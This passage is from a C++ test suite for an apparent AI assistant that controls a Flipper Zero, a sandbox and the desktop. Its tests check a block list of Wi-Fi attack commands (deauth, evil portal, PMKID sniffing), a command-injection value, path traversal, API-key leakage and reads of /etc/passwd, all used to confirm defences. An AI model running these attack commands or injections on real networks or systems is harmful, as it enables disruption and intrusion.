        QVERIFY(!twin.value("aa:bb:cc:00:00:04"));  // hidden, empty name not matched to the other hidden one
    }

    void deauthWatchNamesTheTargetedNetwork()
    {
        // Three frames hammer one BSSID and one hits another; the watch counts
        // the frames and ranks the targets, busiest first. The broadcast
        // address and the board's own banner are not targets.
        const QJsonObject watch = Analysis::parseDeauthWatch(
            "#sniffdeauth\r\nStarting Deauth sniff. Stop with stopscan\r\n"
            "RSSI: -40 FROM: aa:bb:cc:00:00:01 TO: ff:ff:ff:ff:ff:ff reason 7\r\n"
            "RSSI: -42 FROM: aa:bb:cc:00:00:01 TO: 11:22:33:44:55:66 reason 7\r\n"
            "RSSI: -44 FROM: aa:bb:cc:00:00:01 TO: 11:22:33:44:55:66 reason 7\r\n"
            "RSSI: -70 FROM: de:ad:be:ef:00:09 TO: ff:ff:ff:ff:ff:ff reason 1\r\n"
            "> \r\nWEXXY_DONE\r\n");
        QCOMPARE(watch.value("deauth_frames_seen").toInt(), 4);
        const QJsonArray targets = watch.value("targets").toArray();
        QVERIFY(!targets.isEmpty());
        QCOMPARE(targets.first().toObject().value("bssid").toString(), QString("aa:bb:cc:00:00:01"));
        QCOMPARE(targets.first().toObject().value("frames").toInt(), 3);
        // The broadcast address is never reported as a network under attack.
        for (const auto &value : targets)
            QVERIFY(value.toObject().value("bssid").toString() != "ff:ff:ff:ff:ff:ff");
    }

    void wifiOnlyEverListens()
    {
        QVERIFY(Flipper::wifiCommandAllowed("scanap"));
        QVERIFY(Flipper::wifiCommandAllowed("sniffdeauth"));
        // Everything that transmits, impersonates, or gathers cracking
        // material or other people's devices has no script at all.
        for (const QString command : {"attack -t deauth", "attack -t beacon -r", "evilportal -c start", "blespam -t all",
                                      "sniffpmkid", "sniffpmkid -d", "scansta", "sniffprobe", "sniffraw", "sniffpwn",
                                      "scanap\nattack -t deauth", "ssid -a -g 20"}) {
            QVERIFY2(!Flipper::wifiCommandAllowed(command), qPrintable(command));
            QVERIFY(Flipper::wifiScript(command, 5).isEmpty());
        }
        const QString script = Flipper::wifiScript("scanap", 500);
        QVERIFY(script.contains("s.write(\"scanap\\n\")"));
        QVERIFY(script.contains("t<300")); // capped at 60 seconds
        QVERIFY(!script.contains('\n'));
        QCOMPARE(script.count("s.write("), 3); // stopscan, the command, stopscan
    }

    void wifiScanRunsThroughTheFlipper()
    {
        Flipper flipper(false);
        auto *port = new FakePort;
        port->replies["help"] = "help info storage js";
        const QString write = "storage write /ext/apps_data/wexxy/wifi.js";
        port->replies[write] = "Just write your text data. New line by Ctrl+Enter, exit by Ctrl+C.\r\n";
        port->streaming << write;
        port->replies["js /ext/apps_data/wexxy/wifi.js"] =
            "Running script\r\n#scanap\r\nStarting AP scan. Stop with stopscan\r\n"
            "RSSI: -61 Ch: 6 BSSID: aa:bb:cc:00:00:09 ESSID: Test net\r\n#stopscan\r\nWEXXY_DONE\r\nScript done!";
        flipper.setMirror(false);
        flipper.attach(port);
        QTRY_VERIFY(flipper.connected());
        QTRY_VERIFY(!flipper.busy());

        QJsonObject result;
        flipper.call("wifi_scan", {{"seconds", 3}}, [&result](const QJsonObject &reply) { result = reply; });
        QTRY_VERIFY(!result.isEmpty());
        QVERIFY(result.value("ok").toBool());
        QCOMPARE(result.value("data").toObject().value("networks").toArray().size(), 1);
        QCOMPARE(QString::fromUtf8(port->typed), Flipper::wifiScript("scanap", 3));

        // A quiet deauth watch reports nothing, however chatty the board is.
        port->replies["js /ext/apps_data/wexxy/wifi.js"] =
            "Running script\r\n#stopscan\r\n#sniffdeauth\r\nStarting Deauth sniff. Stop with stopscan\r\n> \r\nWEXXY_DONE\r\nScript done!";
        result = {};
        flipper.call("wifi_deauth_watch", {{"seconds", 3}}, [&result](const QJsonObject &reply) { result = reply; });
        QTRY_VERIFY(!result.isEmpty());
        QCOMPARE(result.value("data").toObject().value("deauth_frames_seen").toInt(), 0);
        QCOMPARE(QString::fromUtf8(port->typed).right(Flipper::wifiScript("sniffdeauth", 3).size()), Flipper::wifiScript("sniffdeauth", 3));

        // Without the board, Marauder's echo is missing and that is said.
        port->replies["js /ext/apps_data/wexxy/wifi.js"] = "Running script\r\nWEXXY_DONE\r\nScript done!";
        result = {};
        flipper.call("wifi_scan", {}, [&result](const QJsonObject &reply) { result = reply; });
        QTRY_VERIFY(!result.isEmpty());
        QCOMPARE(result.value("error").toObject().value("code").toString(), QString("not_supported"));
    }

    void filesArePulledIntoTheLibraryAndTheSandbox()
    {
        QTemporaryDir dir;
        Backend backend(dir.path(), false);
        auto *port = new FakePort;
        port->replies["help"] = "help info storage";
        port->replies["storage stat /ext/infrared/Remote.ir"] = "File, size: 51b";
        port->replies["storage read /ext/infrared/Remote.ir"] = "Size: 51\r\nFiletype: IR signals file\nVersion: 1\nname: Roku\n\n";
        port->replies["storage list /ext/infrared"] = "\t[F] Remote.ir 51b\r\n\t[D] assets";
        backend.flipper().setMirror(false);
        backend.flipper().attach(port);
        QTRY_VERIFY(backend.flipper().connected());
        QTRY_VERIFY(!backend.flipper().busy());

        QJsonObject listed;
        backend.runTool("list_files", {{"path", "/ext/infrared"}}, [&listed](const QJsonObject &reply) { listed = reply; });
        QTRY_VERIFY(!listed.isEmpty());
        QCOMPARE(listed.value("data").toObject().value("entries").toArray().size(), 2);

        QJsonObject pulled;
        backend.runTool("pull_file", {{"path", "/ext/infrared/Remote.ir"}}, [&pulled](const QJsonObject &reply) { pulled = reply; });
        QTRY_VERIFY(!pulled.isEmpty());
        QVERIFY(pulled.value("ok").toBool());
        const QJsonObject data = pulled.value("data").toObject();
        const int id = pulled.value("capture_id").toInt();
        QVERIFY(id > 0);
        QVERIFY(!data.contains("content_base64"));
        QCOMPARE(data.value("sandbox_path").toString(), QString("/work/Remote.ir"));
        QVERIFY(QFile::exists(QString("%1/files/%2-Remote.ir").arg(dir.path()).arg(id)));

        // A secret path is refused before anything is sent to the Flipper.
        const int before = port->written.size();
        QJsonObject refused;
        backend.runTool("pull_file", {{"path", "/ext/u2f/key.u2f"}}, [&refused](const QJsonObject &reply) { refused = reply; });
        QCOMPARE(refused.value("error").toObject().value("code").toString(), QString("bad_args"));
        QCOMPARE(port->written.size(), before);

        if (!backend.sandbox().problem().isEmpty())
            QSKIP("bubblewrap is not installed");
        QJsonObject ran;
        backend.runTool("run_command", {{"command", "head -1 Remote.ir"}}, [&ran](const QJsonObject &reply) { ran = reply; });
        QTRY_VERIFY_WITH_TIMEOUT(!ran.isEmpty(), 10000);
        QCOMPARE(ran.value("output").toString().trimmed(), QString("Filetype: IR signals file"));
    }

    void sandboxHasWallsOnEverySide()
    {
        QTemporaryDir dir;
        Sandbox sandbox(dir.path() + "/sandbox");
        if (!sandbox.problem().isEmpty())
            QSKIP("bubblewrap is not installed");
        const auto run = [&sandbox](const QString &command, int seconds = 20) {
            QJsonObject result;
            sandbox.run(command, seconds, [&result](const QJsonObject &reply) { result = reply; });
            (void)QTest::qWaitFor([&result] { return !result.isEmpty(); }, 30000);
            return result;
        };
        qputenv("ANTHROPIC_API_KEY", "secret-for-the-test");

        QCOMPARE(run("echo hello && pwd").value("output").toString(), QString("hello\n/work\n"));
        // None of Wexxy's environment, the API key above all.
        QCOMPARE(run("echo \"[$ANTHROPIC_API_KEY]\"; env | grep -c ANTHROPIC").value("output").toString(), QString("[]\n0\n"));
        // No home directory and none of the user's files.
        QVERIFY(run("ls /home 2>&1; ls " + QDir::homePath() + " 2>&1").value("output").toString().contains("No such file"));
        QVERIFY(run("cat /etc/passwd").value("exit_code").toInt() != 0);
        // The system is read-only.
        QVERIFY(run("touch /usr/bin/x").value("exit_code").toInt() != 0);
        // No network: not even a route out.
        QVERIFY(run("python3 -c \"import socket; socket.create_connection(('1.1.1.1', 53), 3)\"").value("exit_code").toInt() != 0);
        // Only its own processes.
        QVERIFY(run("ls /proc | grep -c '^[0-9]'").value("output").toString().trimmed().toInt() < 6);

        // Files last between commands, in the scratch folder only.
        run("echo kept > note.txt");
        QCOMPARE(run("cat note.txt").value("output").toString(), QString("kept\n"));
        QVERIFY(QFile::exists(sandbox.directory() + "/note.txt"));

        // Runaway commands are stopped, and runaway output is cut.
        const QJsonObject slow = run("sleep 30", 1);
        QVERIFY(slow.value("timed_out").toBool());
        const QJsonObject loud = run("yes | head -c 200000");
        QVERIFY(loud.value("truncated").toBool());
        QCOMPARE(loud.value("output").toString().size(), Sandbox::MaxOutput);
        QCOMPARE(run("exit 7").value("exit_code").toInt(), 7);
        qunsetenv("ANTHROPIC_API_KEY");

        // Names can't climb out of the scratch folder.
        QCOMPARE(sandbox.place("../../escape.txt", "x"), QString("/work/escape.txt"));
        QVERIFY(!QFile::exists(dir.path() + "/escape.txt"));
        QVERIFY(sandbox.place(".bashrc", "x").isEmpty());
    }

    // --- backend ---

    void byteCardsRenderFromTheCapture()
    {
        QTemporaryDir dir;
        Backend backend(dir.path(), false);
        const int id = backend.captures().add(Analysis::lfrfid("EM4100", QByteArray::fromHex("1A00C0FFEE")));

        const QJsonArray cards{
            QJsonObject{{"type", "bits"}, {"title", "Frame"}, {"capture_id", id},
                        {"rows", QJsonArray{QJsonArray{"made up", "1010"}}}},
            QJsonObject{{"type", "hex"}, {"title", "Bytes"}, {"capture_id", id}},
            QJsonObject{{"type", "bits"}, {"title", "Missing"}, {"capture_id", 999}},
            QJsonObject{{"type", "explain"}, {"title", "Why"},
                        {"levels", QJsonObject{{"basics", "a"}, {"bytes", "b"}, {"protocol", "c"}}}},
        };
        const QVariantList resolved = backend.resolveCards(cards);
        QCOMPARE(resolved.size(), 4);
        // The model's own rows are ignored; the frame comes from the library.
        const QVariantList bits = resolved[0].toMap().value("rows").toList();
        QCOMPARE(bits.size(), 13);
        QCOMPARE(bits[0].toStringList(), QStringList({"header", "111111111"}));
        QCOMPARE(resolved[1].toMap().value("rows").toList()[0].toStringList()[1], QString("1A 00 C0 FF EE"));
        QCOMPARE(resolved[2].toMap().value("type").toString(), QString("alert"));
        QCOMPARE(resolved[3].toMap().value("levels").toStringList(), QStringList({"a", "b", "c"}));

        QVERIFY(Backend::cardMarkdown(resolved[0].toMap()).startsWith("### Frame\n\n- `header  111111111`"));
    }

    // --- desktop ---

    void windowsAreListedWithFocusAndVisibility()
    {
        const QJsonObject data = Desktop::windowsFrom(desktopClients(), desktopMonitors());
        const QJsonArray windows = data.value("windows").toArray();
        QCOMPARE(windows.size(), 3); // the unmapped one is left out
        QCOMPARE(windows.at(0).toObject().value("app").toString(), QString("chromium"));
        QCOMPARE(windows.at(0).toObject().value("focused").toBool(), true);
        QCOMPARE(windows.at(0).toObject().value("on_screen").toBool(), true);
        QCOMPARE(windows.at(1).toObject().value("on_screen").toBool(), false); // workspace 2
        QCOMPARE(windows.at(1).toObject().value("workspace").toString(), QString("2"));
        QCOMPARE(windows.at(2).toObject().value("on_screen").toBool(), true); // the special workspace is up
        QCOMPARE(data.value("screens").toArray().at(0).toObject().value("name").toString(), QString("eDP-1"));
    }

    void onlyWhatIsShowingCanBeCaptured()
    {
        QString what, error;
        QCOMPARE(Desktop::grimArguments(desktopClients(), desktopMonitors(), "", &what, &error),
                 QStringList({"-o", "eDP-1", "-"}));
        QCOMPARE(what, QString("screen eDP-1"));
        QCOMPARE(Desktop::grimArguments(desktopClients(), desktopMonitors(), "0xa1", &what, &error),
                 QStringList({"-g", "10,36 900x700", "-"}));
        QVERIFY(what.contains("Inbox"));
        QVERIFY(Desktop::grimArguments(desktopClients(), desktopMonitors(), "0xb2", &what, &error).isEmpty());
        QVERIFY(error.contains("workspace 2"));
        QVERIFY(Desktop::grimArguments(desktopClients(), desktopMonitors(), "0xdead", &what, &error).isEmpty());
        QVERIFY(error.contains("list_windows"));
    }

    void picturesAreShrunkToFit()
    {
        const auto png = [](int width, int height) {
            QImage image(width, height, QImage::Format_RGB32);
            image.fill(Qt::white);
            QByteArray bytes;
            QBuffer buffer(&bytes);
            buffer.open(QIODevice::WriteOnly);
            image.save(&buffer, "PNG");
            return bytes;
        };
        QSize size;
        QVERIFY(!Desktop::fitForModel(png(3840, 2160), &size).isEmpty());
        QCOMPARE(size, QSize(1920, 1080));
        Desktop::fitForModel(png(800, 600), &size);
        QCOMPARE(size, QSize(800, 600));
        QVERIFY(Desktop::fitForModel("not a picture").isEmpty());
    }

    void desktopToolsAreOffOutsideARealSession()
    {
        Desktop desktop(false);
        QVERIFY(desktop.tools().isEmpty());
        QJsonObject result;
        desktop.call("look_at_desktop", {}, [&result](const QJsonObject &answer) { result = answer; });
        QCOMPARE(result.value("ok").toBool(), false);
        QVERIFY(Desktop::handles("read_selection"));
        QVERIFY(!Desktop::handles("rfid_read"));

        // A failed look still lands in the card of what he did.
        QTemporaryDir dir;
        Backend backend(dir.path(), false);
        QVERIFY(backend.desktopLine().contains("can't see"));
        backend.runTool("look_at_desktop", {}, [](const QJsonObject &) {});
        backend.show({{"mood", "happy"}, {"line", "Hi!"}});
        QCOMPARE(backend.cards().last().toMap().value("rows").toList().first().toStringList().first(),
                 QString("look_at_desktop"));
    }

    void noteCardsCarryProse()
    {
        QString error;
        const QJsonObject note{{"type", "note"}, {"title", "Suggested rewrite"}, {"text", "Dear team,"}};
        QVERIFY(Brain::validateRespond({{"mood", "happy"}, {"line", "Hi!"}, {"cards", QJsonArray{note}}}, &error));
        QTemporaryDir dir;
        Backend backend(dir.path(), false);
        const QVariantList resolved = backend.resolveCards({note});
        QCOMPARE(resolved[0].toMap().value("text").toString(), QString("Dear team,"));
        QCOMPARE(Backend::cardMarkdown(resolved[0].toMap()), QString("### Suggested rewrite\n\nDear team,\n"));
    }

    void notesAreKeptBetweenSessions()
    {
        QTemporaryDir dir;
        {
            Notes notes(dir.path());
            QString error;
            QCOMPARE(notes.add("  The blue fob   opens the garage. ", &error), 1);
            QCOMPARE(notes.add("Prefers short answers."), 2);
            QCOMPARE(notes.add(QString(301, 'a'), &error), -1);
            QVERIFY(error.contains("300"));
            QVERIFY(notes.remove(1));
            QVERIFY(!notes.remove(1));
        }
        Notes again(dir.path());
        QCOMPARE(again.all().size(), 1);
        QVERIFY(again.asPrompt().startsWith("- [2] Prefers short answers."));

        // Through his own tools, and shown with the reply like anything he does.
        Backend backend(dir.path(), false);
        QJsonObject result;
        backend.runTool("remember", {{"note", "The TV is a Samsung."}}, [&result](const QJsonObject &r) { result = r; });
        QCOMPARE(result.value("data").toObject().value("note_id").toInt(), 3);
        backend.runTool("forget", {{"note_id", 2}}, [&result](const QJsonObject &r) { result = r; });
        QVERIFY(result.value("ok").toBool());
        QCOMPARE(backend.notes().all().size(), 1);
        backend.show({{"mood", "happy"}, {"line", "Noted!"}});
        QCOMPARE(backend.cards().last().toMap().value("rows").toList().size(), 2);
    }

    void capturesCanBeNamedAndRecognised()
    {
        QTemporaryDir dir;
        Backend backend(dir.path(), false);
        const QJsonObject fob = Analysis::lfrfid("EM4100", QByteArray::fromHex("1A00C0FFEE"));
        const int first = backend.captures().add(fob);
        QJsonObject result;
        backend.runTool("capture_label", {{"capture_id", first}, {"label", "gym fob"}}, [&result](const QJsonObject &r) { result = r; });
        QCOMPARE(result.value("data").toObject().value("label").toString(), QString("gym fob"));
        QCOMPARE(backend.captures().search("gym").size(), 1);
        backend.runTool("capture_label", {{"capture_id", 99}, {"label", "x"}}, [&result](const QJsonObject &r) { result = r; });
        QVERIFY(!result.value("ok").toBool());

        // The same bytes read again point back at the named capture; other
        // tags and other kinds don't.
        const int second = backend.captures().add(fob);
        const QJsonArray same = backend.captures().sameAs("rfid", "1A00C0FFEE", second);
        QCOMPARE(same.size(), 1);
        QCOMPARE(same[0].toObject().value("label").toString(), QString("gym fob"));
        QVERIFY(backend.captures().sameAs("rfid", "1A00C0FFEF", second).isEmpty());
        QVERIFY(backend.captures().sameAs("nfc", "1A00C0FFEE", second).isEmpty());
        QVERIFY(backend.captures().sameAs("rfid", "%", second).isEmpty());
    }

    void actingToolsWaitForAYes()
    {
        QTemporaryDir dir;
        Backend backend(dir.path(), false);
        auto *port = new FakePort;
        const QByteArray key = "Filetype: Flipper RFID key\nVersion: 1\nKey type: EM4100\nData: 1A 00 C0 FF EE\n";
        port->replies["help"] = "help info rfid storage";
        port->replies["storage read /ext/lfrfid/Door.rfid"] = "Size: " + QString::number(key.size()) + "\r\n" + QString::fromUtf8(key);
        port->replies["rfid emulate EM4100 1A00C0FFEE"] = "Emulating EM4100...\r\nPress Ctrl+C to abort";
        port->streaming << "rfid emulate EM4100 1A00C0FFEE";
        backend.flipper().attach(port);
        QTRY_VERIFY(backend.flipper().connected());
        QTRY_VERIFY(!backend.flipper().busy());
        backend.flipper().setMirror(false);
        const int before = port->written.size();
        const QJsonObject input{{"path", "/ext/lfrfid/Door.rfid"}, {"seconds", 2}};

        // Asked, and refused: nothing reaches the Flipper.
        QJsonObject result;
        backend.runTool("emulate_saved", input, [&result](const QJsonObject &r) { result = r; });
        QVERIFY(result.isEmpty());
        QVERIFY(!backend.confirmText().isEmpty());
        QCOMPARE(backend.confirmDetail(), QString("/ext/lfrfid/Door.rfid"));
        QCOMPARE(backend.state().value("confirm").toObject().value("text").toString(), backend.confirmText());
        backend.say("No."); // said aloud counts
        QCOMPARE(result.value("error").toObject().value("code").toString(), QString("denied"));
        QVERIFY(backend.confirmText().isEmpty());
        QCOMPARE(port->written.size(), before);

        // Asked again, and allowed: emulated for the time given, then stopped.
        result = {};
        backend.runTool("emulate_saved", input, [&result](const QJsonObject &r) { result = r; });
        QVERIFY(backend.command({{"cmd", "confirm"}, {"text", "yes"}}).value("ok").toBool());
        QTRY_VERIFY_WITH_TIMEOUT(!result.isEmpty(), 8000);
        QVERIFY(result.value("ok").toBool());
        QCOMPARE(port->written.mid(before), QStringList({"storage read /ext/lfrfid/Door.rfid", "rfid emulate EM4100 1A00C0FFEE", "^C"}));
        QVERIFY(!backend.command({{"cmd", "confirm"}, {"text", "yes"}}).value("ok").toBool()); // nothing waiting

        // "Always" stops the asking for that kind of action only.
        result = {};
        backend.runTool("emulate_saved", {{"path", "/ext/u2f/key.rfid"}}, [&result](const QJsonObject &r) { result = r; });
        backend.answerConfirm("always");
        QCOMPARE(result.value("error").toObject().value("code").toString(), QString("bad_args")); // not a saved tag
        QCOMPARE(backend.trusted(), QStringList({"emulate"}));
        result = {};
        backend.runTool("emulate_saved", {{"path", "/ext/nfc/x.txt"}}, [&result](const QJsonObject &r) { result = r; });
        QVERIFY(!result.isEmpty()); // went straight through, and was refused on its merits
        QVERIFY(backend.confirmText().isEmpty());
    }

    void desktopActionsAreFencedIn()
    {
        QCOMPARE(Desktop::confirmKind("type_text"), QString("typing"));
        QCOMPARE(Desktop::confirmKind("copy_text"), QString("clipboard"));
        QCOMPARE(Desktop::confirmKind("manage_window"), QString("windows"));
        QCOMPARE(Desktop::confirmKind("open_on_desktop"), QString("opening"));
        QVERIFY(Desktop::confirmKind("look_at_desktop").isEmpty());
        QVERIFY(Desktop::confirmKind("set_reminder").isEmpty());
        QCOMPARE(Desktop::describe("copy_text", {{"text", "hello"}}).value("detail").toString(), QString("hello"));

        // Window actions only name windows that exist, and nothing typed by
        // the model ends up inside the dispatcher unchecked.
        const QJsonArray clients = desktopClients() << QJsonObject{{"address", "0x55aa01"}, {"class", "foot"}};
        QString error;
        QCOMPARE(Desktop::dispatcher("focus", "0x55aa01", 0, clients, &error),
                 QString("hl.dsp.focus({ window = \"address:0x55aa01\" })"));
        QCOMPARE(Desktop::dispatcher("move_to_workspace", "0x55aa01", 3, clients, &error),
                 QString("hl.dsp.window.move({ workspace = \"3\", follow = false, window = \"address:0x55aa01\" })"));
        QCOMPARE(Desktop::dispatcher("workspace", "", 4, clients, &error), QString("hl.dsp.focus({ workspace = \"4\" })"));
        QVERIFY(Desktop::dispatcher("close", "0x55aa02", 0, clients, &error).isEmpty());
        QVERIFY(Desktop::dispatcher("close", "0x55aa01\" }) os.exit(", 0, clients, &error).isEmpty());
        QVERIFY(Desktop::dispatcher("move_to_workspace", "0x55aa01", 11, clients, &error).isEmpty());
        QVERIFY(Desktop::dispatcher("explode", "0x55aa01", 0, clients, &error).isEmpty());

        // Apps are found by the name their desktop entry gives.
        QTemporaryDir dir;
        write(dir.path() + "/firefox.desktop", "[Desktop Entry]\nType=Application\nName=Firefox\n[Desktop Action new]\nName=New Window\n");
        write(dir.path() + "/files.desktop", "[Desktop Entry]\nType=Application\nName=Files\n");
        write(dir.path() + "/file-roller.desktop", "[Desktop Entry]\nType=Application\nName=File Roller\n");
        write(dir.path() + "/hidden.desktop", "[Desktop Entry]\nType=Application\nName=Hidden Thing\nNoDisplay=true\n");
        const QJsonArray apps = Desktop::appsIn({dir.path()});
        QCOMPARE(apps.size(), 3);
        QCOMPARE(Desktop::appFor(apps, "firefox"), QString("firefox.desktop"));
        QCOMPARE(Desktop::appFor(apps, "Files"), QString("files.desktop")); // exact beats partial
        QVERIFY(Desktop::appFor(apps, "file").isEmpty());                    // two fit: ask, don't guess
        QVERIFY(Desktop::appFor(apps, "Hidden Thing").isEmpty());
    }

    void withoutAFlipperOnlyTheLibraryIsOnOffer()
    {
        QTemporaryDir dir;
        Backend backend(dir.path(), false);
        QStringList names;
        for (const auto &tool : backend.tools())
            names << tool.toObject().value("name").toString();
        names.removeAll("run_command"); // offered only where bubblewrap is installed
        QCOMPARE(names, QStringList({"capture_search", "capture_get", "capture_label", "remember", "forget"}));
        QVERIFY(backend.statusLine().contains("not connected"));
        QCOMPARE(backend.command({{"cmd", "mood"}, {"text", "excited"}}).value("ok").toBool(), true);
        QCOMPARE(backend.mood(), QString("excited"));
        QVERIFY(!backend.command({{"cmd", "mood"}, {"text", "grumpy"}}).value("ok").toBool());
    }

    void handsFreeClipEndsWhenTheSpeakerStops()
    {
        const auto levels = [](std::initializer_list<QPair<int, double>> runs) {
            QList<double> list;
            for (const auto &run : runs)
                for (int i = 0; i < run.first; ++i)
                    list << run.second;
            return list;
        };
        // Room noise at 80, speech at 2000, in tenths of a second.
        QCOMPARE(Voice::endpoint(levels({{3, 80}})), 0);                         // too soon to tell
        QCOMPARE(Voice::endpoint(levels({{10, 80}, {15, 2000}})), 0);            // still talking
        QCOMPARE(Voice::endpoint(levels({{10, 80}, {15, 2000}, {17, 80}})), 0);  // a pause, not the end
        QCOMPARE(Voice::endpoint(levels({{10, 80}, {15, 2000}, {18, 80}})), 1);  // done: send it
        QCOMPARE(Voice::endpoint(levels({{49, 80}})), 0);
        QCOMPARE(Voice::endpoint(levels({{50, 80}})), -1);                       // nobody spoke
        QCOMPARE(Voice::endpoint(levels({{5, 80}, {294, 2000}})), 0);            // a long sentence
        QCOMPARE(Voice::endpoint(levels({{5, 80}, {295, 2000}})), 1);            // long enough
        // A loud room is still just the room, and one bump isn't speech.
        QCOMPARE(Voice::endpoint(levels({{3, 3}, {20, 1100}, {1, 2600}, {30, 1200}})), -1);
        QCOMPARE(Voice::endpoint(levels({{3, 3}, {10, 1100}, {12, 6000}, {18, 1200}})), 1);
    }

    void wakePhrasesAreSpelledForTheRecognizer()
    {
        QCOMPARE(Wake::spoken({"Hey Wexbide", "  hey   dolphin ", "hey wex bide", ""}),
                 QStringList({"hey wex bide", "hey dolphin"}));
    }

    void stateCarriesWhatThePluginDraws()
    {
        QTemporaryDir dir;
        Backend backend(dir.path(), false);
        QSignalSpy changes(&backend, &Backend::stateChanged);
        backend.setMood("excited");
        QVERIFY(!changes.isEmpty());
        const QJsonObject state = backend.state();
        QCOMPARE(state.value("mood").toString(), QString("excited"));
        QCOMPARE(state.value("animation").toObject().value("name").toString(), QString("L1_Furippa1_128x64"));
        // The wake word is off until it is switched on.
        QCOMPARE(state.value("wake").toObject().value("enabled").toBool(), false);
        QCOMPARE(state.value("mic").toString(), QString("idle"));

        // His view of the desktop is on until it is switched off; off, the
        // tools can't be run even by name.
        QCOMPARE(state.value("desktop").toObject().value("enabled").toBool(), true);
        QVERIFY(!backend.command({{"cmd", "desktop"}, {"text", "sideways"}}).value("ok").toBool());
        QVERIFY(backend.command({{"cmd", "desktop"}, {"text", "off"}}).value("ok").toBool());
        QCOMPARE(backend.state().value("desktop").toObject().value("enabled").toBool(), false);
        QVERIFY(backend.desktopLine().contains("switched off"));
        QJsonObject look;
        backend.runTool("look_at_desktop", {}, [&look](const QJsonObject &result) { look = result; });
        QVERIFY(look.value("error").toObject().value("message").toString().contains("switched off"));
        backend.command({{"cmd", "desktop"}, {"text", "on"}});

        // The frames the plugin loads are written in playing order.
        const QJsonObject index = Lcd::exportAnimations(dir.path() + "/frames");
        QCOMPARE(index.size(), 11);
        const int frames = index.value("L1_Tv_128x47").toObject().value("frames").toInt();
        QVERIFY(frames > 1);
        QVERIFY(QFile::exists(QString("%1/frames/L1_Tv_128x47/%2.png").arg(dir.path()).arg(frames - 1)));
        QCOMPARE(QImage(dir.path() + "/frames/L1_Tv_128x47/0.png").size(), QSize(128, 64));
    }

    // --- theme and translator ---

    void themeFallsBack()
    {
        QTemporaryDir dir;
        Theme theme(dir.path());
        QCOMPARE(theme.accent(), QString("#FFD60A"));
        QCOMPARE(theme.accentForeground(), QString("black"));
    }

    void themeReadsAccent()
    {
        QTemporaryDir dir;
        QDir(dir.path()).mkpath("theme");
        write(dir.path() + "/theme/colors.toml", "accent = \"#112233\"\n");
        Theme theme(dir.path());
        QCOMPARE(theme.accent(), QString("#112233"));
        QCOMPARE(theme.accentForeground(), QString("white"));
    }

    void themeFollowsHyprlandRounding()
    {
        QTemporaryDir dir;
        const QString response = dir.filePath("response.json"), command = dir.filePath("hyprctl");
        write(command, "#!/bin/sh\ncat '" + response.toUtf8() + "'\n");
        QVERIFY(QFile::setPermissions(command, QFile::ReadOwner | QFile::WriteOwner | QFile::ExeOwner));
        write(response, "{\"int\":0}");

        Theme theme(dir.path(), nullptr, command);
        QCOMPARE(theme.radius(), 0);
        write(response, "{\"int\":6}");
        QTRY_COMPARE(theme.radius(), 6);
    }

    void translatorFallsBackToEnglish()
    {
        QTemporaryDir dir;
        Translator translator(dir.path() + "/language", dir.path());
        QCOMPARE(translator.language(), QString("en"));
        QVERIFY(translator.translate("Main", "Quit").isNull());
    }

    void translatorFollowsTheLanguageFile()
    {
        QTemporaryDir dir;
        write(dir.path() + "/language", "pt-BR\n");
        write(dir.path() + "/pt.json", R"({"Save": "Guardar", "Open": "Abrir"})");
        write(dir.path() + "/pt-BR.json", R"({"Save": "Salvar"})");

        Translator translator(dir.path() + "/language", dir.path());
        QCOMPARE(translator.language(), QString("pt-BR"));
        QCOMPARE(translator.translate("Main", "Save"), QString("Salvar"));
        QCOMPARE(translator.translate("Main", "Open"), QString("Abrir"));
        QVERIFY(translator.translate("Main", "Quit").isNull());
    }

    void danishCatalogCoversEveryString()
    {
        // Every visible string in the sources has a Danish translation that
        // keeps its placeholders.
        QFile catalog(QFINDTESTDATA("../src/i18n/da.json"));
        QVERIFY(catalog.open(QIODevice::ReadOnly));
        const QJsonObject danish = QJsonDocument::fromJson(catalog.readAll()).object();
        // Written with escapes rather than a raw string, which moc's parser trips over.
        static const QRegularExpression call("\\b(?:qsTr|tr)\\(\"((?:[^\"\\\\]|\\\\.)*)\"");
        const QDir sources(QFileInfo(catalog.fileName()).absolutePath() + "/..");
        int found = 0;
        for (const auto &name : sources.entryList({"*.qml", "*.cpp"})) {
            QFile file(sources.filePath(name));
            QVERIFY(file.open(QIODevice::ReadOnly));
            auto matches = call.globalMatch(QString::fromUtf8(file.readAll()));
            while (matches.hasNext()) {
                const QString text = matches.next().captured(1);
                ++found;
                QVERIFY2(danish.contains(text), qPrintable("untranslated: " + text));
                for (const QString placeholder : {"%1", "%2"})
                    QCOMPARE(danish.value(text).toString().contains(placeholder), text.contains(placeholder));
            }
        }
        QVERIFY(found > 30);
    }

private:
    static QJsonArray desktopClients()
    {
        const auto client = [](const QString &address, const QString &app, const QString &title, int workspace,
                               int history, bool mapped = true) {
            return QJsonObject{{"address", address}, {"class", app}, {"title", title}, {"mapped", mapped},
                               {"hidden", false}, {"focusHistoryID", history},
                               {"at", QJsonArray{10, 36}}, {"size", QJsonArray{900, 700}},
                               {"workspace", QJsonObject{{"id", workspace}, {"name", workspace < 0 ? QString("special:scratch")
                                                                                                 : QString::number(workspace)}}}};
        };
        return {client("0xa1", "chromium", "Inbox - Mail", 1, 0), client("0xb2", "Alacritty", "nvim", 2, 1),
                client("0xc3", "org.gnome.Calculator", "Calculator", -98, 2), client("0xd4", "ghost", "", 1, 3, false)};
    }

    static QJsonArray desktopMonitors()
    {
        return {QJsonObject{{"name", "eDP-1"}, {"focused", true},
                            {"activeWorkspace", QJsonObject{{"id", 1}, {"name", "1"}}},
                            {"specialWorkspace", QJsonObject{{"id", -98}, {"name", "special:scratch"}}}}};
    }

    static void write(const QString &path, const QByteArray &contents)
    {
        QFile file(path);
        QVERIFY(file.open(QIODevice::WriteOnly));
        file.write(contents);
    }
};

QTEST_MAIN(WexxyTests)
#include "wexxy_tests.moc"
